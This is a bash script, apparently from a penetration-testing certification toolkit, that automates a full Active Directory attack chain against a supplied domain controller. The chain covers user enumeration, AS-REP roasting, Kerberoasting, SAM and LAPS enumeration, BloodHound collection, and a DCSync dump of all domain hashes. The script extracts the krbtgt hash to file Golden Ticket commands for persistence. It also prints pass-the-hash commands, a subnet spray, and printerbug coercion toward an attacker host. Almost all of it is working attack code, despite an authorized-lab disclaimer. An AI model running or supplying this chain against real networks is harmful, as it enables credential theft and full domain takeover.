#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Full AD Attack Chain
#
# Usage:
#   ./ad_full_attack.sh <DC_IP> <DOMAIN> [USER] [PASS] [HASH]
#
# Example:
#   ./ad_full_attack.sh 10.10.10.10 corp.local               # anonymous/null session
#   ./ad_full_attack.sh 10.10.10.10 corp.local john P@ssw0rd # authenticated
#   ./ad_full_attack.sh 10.10.10.10 corp.local admin '' aad3b435...  # PtH
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

DC_IP="${1:-}"
DOMAIN="${2:-}"
AD_USER="${3:-}"
AD_PASS="${4:-}"
AD_HASH="${5:-}"

if [[ -z "$DC_IP" || -z "$DOMAIN" ]]; then
    echo "Usage: $0 <DC_IP> <DOMAIN> [USER] [PASS] [NTLM_HASH]"
    echo "  Example: $0 10.10.10.10 corp.local"
    echo "  Example: $0 10.10.10.10 corp.local john 'P@ssw0rd'"
    exit 1
fi

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()    { echo -e "${GREEN}[+]${NC} $1"; }
warn()  { echo -e "${YELLOW}[!]${NC} $1"; }
info()  { echo -e "${BLUE}[*]${NC} $1"; }
hit()   { echo -e "${RED}[!!!]${NC} $1"; }
label() { echo -e "\n${CYAN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"; }
section(){ echo -e "\n${CYAN}╔══ $1 ══╗${NC}"; }

OUT="/tmp/ad_attack_${DC_IP//./}_$(date +%s)"
mkdir -p "$OUT"

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║       FULL ACTIVE DIRECTORY ATTACK CHAIN                ║"
echo "║  Kerberoast → AS-REP → DCSync → PtH → PtT → BloodHound ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"
echo "DC IP   : $DC_IP"
echo "Domain  : $DOMAIN"
echo "User    : ${AD_USER:-<anonymous>}"
echo "Output  : $OUT"
echo

# Build CrackMapExec auth flags as an array, not a flat string - a flat
# string expanded unquoted later (for word-splitting) turns any embedded
# quote characters into literal parts of the argument instead of shell
# quoting, so a password like P@ssw0rd! would actually be sent to
# crackmapexec as the 11-character literal string 'P@ssw0rd!' (with the
# quote marks included), breaking authentication silently.
CME_FLAGS=()
if [[ -n "$AD_HASH" ]]; then
    CME_FLAGS=(-H "$AD_HASH")
    info "Using Pass-the-Hash authentication"
elif [[ -n "$AD_PASS" ]]; then
    CME_FLAGS=(-p "$AD_PASS")
    info "Using password authentication"
else
    warn "No credentials — attempting null/anonymous sessions only"
fi

# ─────────────────────────────────────────────
# PHASE 0: Domain Recon (no creds needed)
# ─────────────────────────────────────────────
section "PHASE 0: DOMAIN RECON"

info "Enumerating domain info via LDAP..."
{
    echo "=== Domain Info - $(date) ==="
    # Domain controllers
    nslookup -type=SRV _ldap._tcp.dc._msdcs."$DOMAIN" "$DC_IP" 2>/dev/null || true
    # Try anonymous LDAP
    ldapsearch -x -H "ldap://$DC_IP" -b "" -s base 2>/dev/null | head -n 20 || true
} > "$OUT/00_domain_recon.txt" 2>&1
ok "Domain recon → $OUT/00_domain_recon.txt"

# ─────────────────────────────────────────────
# PHASE 1: User Enumeration (no lockout)
# ─────────────────────────────────────────────
section "PHASE 1: USER ENUMERATION"

info "Enumerating users via Kerberos (no lockout risk)..."
{
    echo "=== Kerbrute User Enum ==="
    if command -v kerbrute >/dev/null 2>&1; then
        kerbrute userenum \
            -d "$DOMAIN" \
            --dc "$DC_IP" \
            /usr/share/seclists/Usernames/Names/names.txt \
            2>/dev/null
    else
        warn "kerbrute not found. Using impacket..."
        # Try null LDAP user enum
        if command -v impacket-GetADUsers >/dev/null 2>&1; then
            impacket-GetADUsers "$DOMAIN/" -dc-ip "$DC_IP" -all 2>/dev/null
        fi
    fi
} | tee "$OUT/01_users.txt"

# CrackMapExec user enum (with creds)
if [[ -n "$AD_USER" ]] && command -v crackmapexec >/dev/null 2>&1; then
    crackmapexec smb "$DC_IP" \
        -u "$AD_USER" "${CME_FLAGS[@]}" \
        --users 2>/dev/null >> "$OUT/01_users.txt" || true
fi

USER_COUNT=$(grep -c "VALID\|[Uu]ser" "$OUT/01_users.txt" 2>/dev/null || echo 0)
ok "User enum complete. ~$USER_COUNT results → $OUT/01_users.txt"

# ─────────────────────────────────────────────
# PHASE 2: AS-REP Roasting (no creds needed!)
# ─────────────────────────────────────────────
section "PHASE 2: AS-REP ROASTING"
info "Finding accounts with Kerberos pre-auth disabled..."

{
    if command -v impacket-GetNPUsers >/dev/null 2>&1; then
        # With user list from phase 1
        grep -oE '[a-zA-Z0-9._-]+@' "$OUT/01_users.txt" 2>/dev/null | \
            sed "s/@//" > "$OUT/user_list.txt" || true

        impacket-GetNPUsers \
            "${DOMAIN}/" \
            -dc-ip "$DC_IP" \
            -no-pass \
            -usersfile "$OUT/user_list.txt" \
            -format hashcat \
            2>/dev/null
    fi
} | tee "$OUT/02_asrep_hashes.txt"

ASREP_COUNT=$(grep -c '^\$krb5asrep' "$OUT/02_asrep_hashes.txt" 2>/dev/null || echo 0)
if [[ "$ASREP_COUNT" -gt 0 ]]; then
    hit "AS-REP hashes found: $ASREP_COUNT"
    echo
    hit "CRACK COMMAND:"
    echo "  hashcat -m 18200 $OUT/02_asrep_hashes.txt /usr/share/wordlists/rockyou.txt --force"
    echo "  john $OUT/02_asrep_hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt"
fi

# ─────────────────────────────────────────────
# PHASE 3: Kerberoasting (needs any valid user)
# ─────────────────────────────────────────────
section "PHASE 3: KERBEROASTING"

if [[ -n "$AD_USER" ]]; then
    info "Finding SPNs and requesting service tickets..."

    {
        if command -v impacket-GetUserSPNs >/dev/null 2>&1; then
            if [[ -n "$AD_HASH" ]]; then
                impacket-GetUserSPNs \
                    "${DOMAIN}/${AD_USER}" \
                    -dc-ip "$DC_IP" \
                    -hashes ":${AD_HASH}" \
                    -request -outputfile "$OUT/03_kerberoast_hashes.txt" \
                    2>/dev/null
            elif [[ -n "$AD_PASS" ]]; then
                impacket-GetUserSPNs \
                    "${DOMAIN}/${AD_USER}:${AD_PASS}" \
                    -dc-ip "$DC_IP" \
                    -request -outputfile "$OUT/03_kerberoast_hashes.txt" \
                    2>/dev/null
            fi
        fi
    }

    KERB_COUNT=$(grep -c '^\$krb5tgs' "$OUT/03_kerberoast_hashes.txt" 2>/dev/null || echo 0)
    if [[ "$KERB_COUNT" -gt 0 ]]; then
        hit "Kerberoastable service accounts: $KERB_COUNT"
        hit "CRACK COMMAND:"
        echo "  hashcat -m 13100 $OUT/03_kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt --force"
    else
        warn "No Kerberoastable accounts found (or no creds provided)."
    fi
else
    warn "Skipping Kerberoasting — no credentials provided."
fi

# ─────────────────────────────────────────────
# PHASE 4: SMB / LDAP Enumeration
# ─────────────────────────────────────────────
section "PHASE 4: SMB & LDAP ENUMERATION"

if [[ -n "$AD_USER" ]] && command -v crackmapexec >/dev/null 2>&1; then
    info "Running CrackMapExec SMB recon..."
    {
        echo "=== Shares ==="
        crackmapexec smb "$DC_IP" -u "$AD_USER" "${CME_FLAGS[@]}" --shares 2>/dev/null
        echo
        echo "=== Password Policy ==="
        crackmapexec smb "$DC_IP" -u "$AD_USER" "${CME_FLAGS[@]}" --pass-pol 2>/dev/null
        echo
        echo "=== Local Admins ==="
        crackmapexec smb "$DC_IP" -u "$AD_USER" "${CME_FLAGS[@]}" --local-auth --sam 2>/dev/null
    } | tee "$OUT/04_smb_enum.txt"

    info "Running LDAP enumeration..."
    {
        echo "=== Domain Admins ==="
        crackmapexec ldap "$DC_IP" -u "$AD_USER" "${CME_FLAGS[@]}" --groups 2>/dev/null | grep -i admin
        echo
        echo "=== LAPS ==="
        crackmapexec ldap "$DC_IP" -u "$AD_USER" "${CME_FLAGS[@]}" -M laps 2>/dev/null
        echo
        echo "=== Admin Count ==="
        crackmapexec ldap "$DC_IP" -u "$AD_USER" "${CME_FLAGS[@]}" --admin-count 2>/dev/null
    } | tee "$OUT/04_ldap_enum.txt"
fi

# ─────────────────────────────────────────────
# PHASE 5: BloodHound Collection
# ─────────────────────────────────────────────
section "PHASE 5: BLOODHOUND COLLECTION"

if [[ -n "$AD_USER" ]]; then
    info "Collecting BloodHound data..."
    mkdir -p "$OUT/bloodhound"

    if command -v bloodhound-python >/dev/null 2>&1; then
        if [[ -n "$AD_HASH" ]]; then
            bloodhound-python \
                -d "$DOMAIN" \
                -u "$AD_USER" \
                --hashes ":${AD_HASH}" \
                -dc "$DC_IP" \
                -ns "$DC_IP" \
                -c All \
                --zip \
                --directory "$OUT/bloodhound/" \
                2>/dev/null && ok "BloodHound data collected → $OUT/bloodhound/"
        elif [[ -n "$AD_PASS" ]]; then
            bloodhound-python \
                -d "$DOMAIN" \
                -u "$AD_USER" \
                -p "$AD_PASS" \
                -dc "$DC_IP" \
                -ns "$DC_IP" \
                -c All \
                --zip \
                --directory "$OUT/bloodhound/" \
                2>/dev/null && ok "BloodHound data collected → $OUT/bloodhound/"
        fi
    else
        warn "bloodhound-python not installed: pip3 install bloodhound"
        info "Manual SharpHound (on Windows target):"
        echo "  SharpHound.exe -c All --zipfilename bh_data"
        echo "  # Download zip to Kali and import into BloodHound GUI"
    fi
else
    warn "Skipping BloodHound — no credentials."
fi

# ─────────────────────────────────────────────
# PHASE 6: DCSync (needs Domain Admin / Replication rights)
# ─────────────────────────────────────────────
section "PHASE 6: DCSYNC (NTDS.DIT DUMP)"

if [[ -n "$AD_USER" ]]; then
    info "Attempting DCSync — dumps all domain hashes..."
    {
        if command -v impacket-secretsdump >/dev/null 2>&1; then
            if [[ -n "$AD_HASH" ]]; then
                impacket-secretsdump \
                    "${DOMAIN}/${AD_USER}" \
                    -hashes ":${AD_HASH}" \
                    -dc-ip "$DC_IP" \
                    -just-dc 2>/dev/null
            elif [[ -n "$AD_PASS" ]]; then
                impacket-secretsdump \
                    "${DOMAIN}/${AD_USER}:${AD_PASS}" \
                    -dc-ip "$DC_IP" \
                    -just-dc 2>/dev/null
            fi
        fi
    } | tee "$OUT/06_dcsync_hashes.txt"

    HASH_COUNT=$(grep -c ':::' "$OUT/06_dcsync_hashes.txt" 2>/dev/null || echo 0)
    if [[ "$HASH_COUNT" -gt 0 ]]; then
        hit "DCSync successful! $HASH_COUNT account hashes dumped → $OUT/06_dcsync_hashes.txt"
        # Extract krbtgt hash for Golden Ticket. secretsdump -just-dc
        # output prefixes each line with the NetBIOS domain name, e.g.
        # "CORP.LOCAL\krbtgt:502:...", so an anchored '^krbtgt:' pattern
        # never matches - this used to silently produce an empty hash
        # every time even on a fully successful DCSync.
        KRBTGT_HASH=$(grep -i 'krbtgt:' "$OUT/06_dcsync_hashes.txt" | cut -d: -f4 | head -n1)
        if [[ -n "$KRBTGT_HASH" ]]; then
            hit "KRBTGT hash: $KRBTGT_HASH"
            echo "  → Can forge Golden Ticket! Save this for persistence."
            {
                echo "KRBTGT HASH: $KRBTGT_HASH"
                echo "Domain: $DOMAIN  |  DC: $DC_IP"
                echo
                echo "Golden Ticket (Impacket):"
                echo "impacket-ticketer -nthash $KRBTGT_HASH -domain-sid <DOMAIN_SID> -domain $DOMAIN Administrator"
                echo "export KRB5CCNAME=Administrator.ccache"
                echo "impacket-psexec -k -no-pass ${DOMAIN}/Administrator@$DC_IP"
            } > "$OUT/GOLDEN_TICKET_COMMANDS.txt"
            ok "Golden ticket commands → $OUT/GOLDEN_TICKET_COMMANDS.txt"
        fi
    else
        warn "DCSync failed — insufficient privileges or no creds."
    fi
fi

# ─────────────────────────────────────────────
# PHASE 7: Pass-the-Hash / Pass-the-Ticket
# ─────────────────────────────────────────────
section "PHASE 7: LATERAL MOVEMENT (PtH / PtT)"

info "Pass-the-Hash commands (use after obtaining NTLM hashes):"
echo
echo -e "${GREEN}[PtH - PSExec]:${NC}"
echo "  impacket-psexec ${DOMAIN}/Administrator@<TARGET_IP> -hashes :NTLM_HASH"
echo
echo -e "${GREEN}[PtH - WMI]:${NC}"
echo "  impacket-wmiexec ${DOMAIN}/Administrator@<TARGET_IP> -hashes :NTLM_HASH"
echo
echo -e "${GREEN}[PtH - SMBExec]:${NC}"
echo "  impacket-smbexec ${DOMAIN}/Administrator@<TARGET_IP> -hashes :NTLM_HASH"
echo
echo -e "${GREEN}[PtH - Evil-WinRM]:${NC}"
echo "  evil-winrm -i <TARGET_IP> -u Administrator -H NTLM_HASH"
echo
echo -e "${GREEN}[PtH - CrackMapExec (spray all hosts)]:${NC}"
echo "  cme smb <SUBNET>/24 -u Administrator -H NTLM_HASH --continue-on-success"
echo
echo -e "${GREEN}[Pass-the-Ticket]:${NC}"
echo "  impacket-ticketer -nthash NTLM_HASH -domain-sid <SID> -domain $DOMAIN -spn cifs/TARGET Administrator"
echo "  export KRB5CCNAME=Administrator.ccache"
echo "  impacket-psexec -k -no-pass ${DOMAIN}/Administrator@$DC_IP"

# ─────────────────────────────────────────────
# PHASE 8: Delegation Attacks
# ─────────────────────────────────────────────
section "PHASE 8: DELEGATION ATTACKS"

if [[ -n "$AD_USER" ]] && command -v impacket-findDelegation >/dev/null 2>&1; then
    info "Finding delegation misconfigurations..."
    {
        if [[ -n "$AD_HASH" ]]; then
            impacket-findDelegation "${DOMAIN}/${AD_USER}" -hashes ":${AD_HASH}" -dc-ip "$DC_IP" 2>/dev/null
        elif [[ -n "$AD_PASS" ]]; then
            impacket-findDelegation "${DOMAIN}/${AD_USER}:${AD_PASS}" -dc-ip "$DC_IP" 2>/dev/null
        fi
    } | tee "$OUT/08_delegation.txt"
fi

echo
echo -e "${GREEN}Unconstrained delegation exploit:${NC}"
echo "  # If you control a machine with unconstrained delegation:"
echo "  # Use SpoolSample/Printerbug to coerce DC authentication → steal TGT"
echo "  impacket-printerbug ${DOMAIN}/${AD_USER}:${AD_PASS}@DC_IP ATTACKER_IP"
echo
echo -e "${GREEN}Constrained delegation S4U2Proxy:${NC}"
echo "  impacket-getST -spn 'cifs/TARGET' ${DOMAIN}/${AD_USER} -hashes :HASH -impersonate Administrator"

# ─────────────────────────────────────────────
# Summary
# ─────────────────────────────────────────────
echo
echo "============================================================"
echo "               AD ATTACK CHAIN SUMMARY"
echo "============================================================"
echo "DC IP      : $DC_IP"
echo "Domain     : $DOMAIN"
echo "Output     : $OUT"
echo
ls "$OUT/" 2>/dev/null
echo "============================================================"
echo
ok "AD attack chain complete!"
echo
info "Next steps:"
echo "  1. Crack any hashes: ./hash_crack.sh $OUT/02_asrep_hashes.txt"
echo "  2. Import BloodHound ZIP into neo4j: neo4j start → bloodhound"
echo "  3. Use DCSync hashes for PtH lateral movement"
echo "  4. Create Golden Ticket for persistence"
